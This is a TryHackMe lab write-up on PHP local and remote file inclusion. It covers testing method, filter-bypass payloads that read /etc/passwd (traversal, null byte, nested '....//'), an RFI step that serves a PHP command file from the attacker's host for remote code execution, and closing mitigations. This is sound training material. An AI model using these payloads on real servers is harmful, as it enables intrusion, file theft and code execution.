# File Inclusion (LFI / RFI) — Methodology, Filter Bypasses & Remote Code Execution

**Category:** Web Application Security — Local & Remote File Inclusion (OWASP Top 10 — Injection)
**Platform:** TryHackMe
**Target:** `webapp.thm` / lab instance at `10.130.165.139`

## Overview

File inclusion vulnerabilities occur when an application lets user-controlled input decide which file gets loaded and processed server-side via functions like PHP's `include()`. This write-up covers the general testing methodology for LFI/RFI, six progressively harder real-world filtering scenarios and their bypasses, and a hands-on practical that escalates from basic input-tab enumeration to full **Remote Code Execution (RCE)** via RFI.

## Part 1 — General Methodology for Testing File Inclusion

A repeatable approach for any file-inclusion target:

1. **Identify entry points.** Not just URL query parameters — user input reaching file-load logic can also come through POST body data, cookies, and HTTP headers.
2. **Observe normal behavior first.** Submit valid input and note the application's expected response, so deviations are easy to spot later.
3. **Submit unexpected input.** Try special characters, path-traversal sequences (`../`), absolute paths (`/etc/passwd`), and non-existent filenames — and watch how the app reacts.
4. **Don't trust the browser alone.** Use **Burp Suite** to intercept and freely modify requests — including POST parameters, cookies, and headers that the browser UI won't let you edit directly.
5. **Pay attention to errors.** Error messages often leak the directory structure, the exact function in use, and any extensions silently appended to input. If errors are suppressed, fall back to trial and error.
6. **Identify filters and validation.** Determine whether `../` is being stripped, a directory is being prepended, or an extension is being appended — understanding the filter is the prerequisite to bypassing it.
7. **Craft the payload** using everything learned about the app's behavior and its filter(s) to reach the target file.

## Part 2 — Practical Challenges (Entry Point Variety)

- **Challenge 1:** Injection point found in a standard form **input field**.
- **Challenge 2:** Injection point found in a **cookie** value — a reminder that entry points aren't limited to visible form fields or URL parameters.
- **Challenge 3:** Changing the request method from **GET to POST** exposed the vulnerable parameter in the body:
  ```
  file=../../../../../etc/passwd%00
  ```
- **Challenge 4 — From LFI to RCE via RFI:** Host a malicious PHP file on an attacker-controlled web server and have the vulnerable `include()` pull and execute it remotely.

  Create a payload that executes a shell command:
  ```bash
  echo '<?php echo `hostname`; ?>' > shell.txt
  ```

  Serve it from the attack machine:
  ```bash
  python3 -m http.server 8000
  ```

  Trigger remote inclusion from the vulnerable endpoint:
  ```
  http://10.130.165.139/playground.php?file=http://10.130.106.98:8000/shell.txt
  ```

  Since `include()` executes any PHP it loads — including PHP fetched over HTTP when `allow_url_include` is enabled — this achieves **remote code execution**: the `hostname` command (or any arbitrary command) runs on the target server, not the attacker's machine.

## Part 3 — Six Real-World Scenarios & Bypasses

### Scenario 1: No Directory Specified

```php
<?PHP
    include($_GET["lang"]);
?>
```
Intended use: `?lang=EN.php` / `?lang=AR.php`. Because no directory is hardcoded and no validation occurs, an attacker supplies an absolute path directly:
```
http://webapp.thm/index.php?lang=/etc/passwd
```

### Scenario 2: A Directory Is Specified in the Include

```php
<?PHP
    include("languages/". $_GET['lang']);
?>
```
The `languages/` prefix is meant to restrict inclusion, but since user input is simply concatenated, path traversal escapes it:
```
http://webapp.thm/index.php?lang=../../../../etc/passwd
```
Submitting an invalid value (e.g. `?lang=THM`) triggers an error that reveals the hardcoded directory prefix — useful black-box recon.

### Scenario 3: Black-Box Testing, Appended Extensions & the Null Byte

An invalid input triggers a verbose error:
```
Warning: include(languages/THM.php): failed to open stream: No such file or directory in /var/www/html/THM-4/index.php on line 12
```
This single message reveals **two** things: the app prepends `languages/` and appends `.php`, *and* the full disk path (`/var/www/html/THM-4/`) — which tells an attacker exactly how many `../` levels are needed.

Traversal alone still fails because `.php` gets appended (`.../etc/passwd.php` doesn't exist). The classic bypass is a **null byte**, which tells the underlying C string functions to stop processing at that point, dropping everything after it (including `.php`):
```
http://webapp.thm/index.php?lang=../../../../etc/passwd%00
```
> **Note:** The null-byte trick was patched in **PHP 5.3.4+** and only works against legacy applications.

### Scenario 4: Keyword Filtering with Path Bypass

When a filter blocks an exact string like `/etc/passwd`, appending trailing characters that the filesystem resolves away (but the filter doesn't recognize) bypasses the check:
```
http://webapp.thm/index.php?lang=/etc/passwd%00
http://webapp.thm/index.php?lang=/etc/passwd/.
```
`/etc/passwd/.` resolves to `/etc/passwd` at the OS level (`.` = current directory), but doesn't match the filter's blocked string.

### Scenario 5: Stripping `../` from Input (Single-Pass Filter Bypass)

A filter that strips `../` in a **single pass** can be defeated by nesting the sequence so that removing the inner `../` leaves a valid one behind:
```
....//....//....//....//....//etc/passwd
```
When each `....//` has its inner `../` stripped, what remains reassembles into a working `../../../../../etc/passwd` — because the filter never re-scans its own output.

### Scenario 6: Forced Directory Prefix

When the app requires input to start with a specific directory (e.g. `languages/`), simply prefix the payload with that expected string and traverse out afterward:
```
http://webapp.thm/index.php?lang=languages/../../../../../etc/passwd
```
The filter's "starts with `languages/`" check passes, and the trailing `../` sequences do the actual traversal.

## Key Takeaways

- **Entry points for file inclusion go far beyond the obvious URL parameter** — cookies, POST bodies, and headers all deserve the same scrutiny.
- **Error messages are a goldmine in black-box testing** — a single stack trace can reveal the include path prefix, the appended extension, and the application's full disk path in one shot.
- **Filters that operate in a single pass are inherently bypassable** by nesting the blocked pattern (`....//` defeating a `../`-stripper is the canonical example).
- **LFI escalates directly to RCE when `include()`/`require()` can fetch remote content** (RFI) — this turns a "read a file" bug into full code execution on the server.
- Legacy techniques like the **null-byte bypass** are a good reminder to always check the target's PHP version before assuming a technique from an older write-up still applies.

## Mitigation

- Never pass user input directly (or via simple concatenation) into `include()`/`require()`/equivalent dynamic-inclusion functions.
- Use a strict **allow-list** of valid filenames/identifiers mapped server-side to actual file paths, rather than trusting any user-supplied path fragment.
- Disable `allow_url_include` (and ideally `allow_url_fopen` where not needed) in `php.ini` to prevent Remote File Inclusion outright.
- Keep PHP and frameworks patched — null-byte injection and similar legacy tricks are closed by modern runtimes, but only if upgraded.
- Apply multiple-pass or recursive sanitization (or better, re-validate the *final resolved path* against an allow-list) instead of a single string-replace for traversal sequences.
- Run the web application with least-privilege filesystem permissions so that even a successful inclusion exposes minimal sensitive data.

## Tools Used

- Burp Suite — intercepting/modifying requests (method switching, cookie and body manipulation)
- `python3 -m http.server` — quick HTTP server to host RFI payloads
- Manual payload crafting — path traversal, null-byte, filter-bypass techniques

---
*Write-up by Fathy Nasef — Red Team / Penetration Testing practice notes.*
